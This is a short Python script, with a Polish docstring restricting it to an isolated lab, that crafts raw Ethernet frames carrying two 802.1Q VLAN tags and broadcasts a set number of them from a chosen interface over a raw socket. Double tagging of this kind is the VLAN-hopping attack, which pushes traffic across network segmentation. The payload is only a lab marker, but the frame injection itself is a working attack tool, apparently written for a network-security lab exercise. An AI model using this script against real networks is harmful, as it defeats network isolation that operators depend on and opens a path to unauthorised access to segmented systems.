"""Ramka z podwójnym znacznikiem 802.1Q (double tagging) — tylko w izolowanym labie 20/03.
Użycie: dtag.py IFACE SRC_MAC OUTER_VID INNER_VID N"""
import socket
import struct
import sys

iface, src, outer, inner, n = sys.argv[1], sys.argv[2], int(sys.argv[3]), int(sys.argv[4]), int(sys.argv[5])
s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
s.bind((iface, 0))
frame = (b"\xff" * 6 + bytes(int(x, 16) for x in src.split(":")) +
         struct.pack("!HH", 0x8100, outer) + struct.pack("!HH", 0x8100, inner) +
         struct.pack("!H", 0x88B5) + b"lab20-double-tag".ljust(46, b"\0"))
for _ in range(n):
    s.send(frame)
print("sent", n)
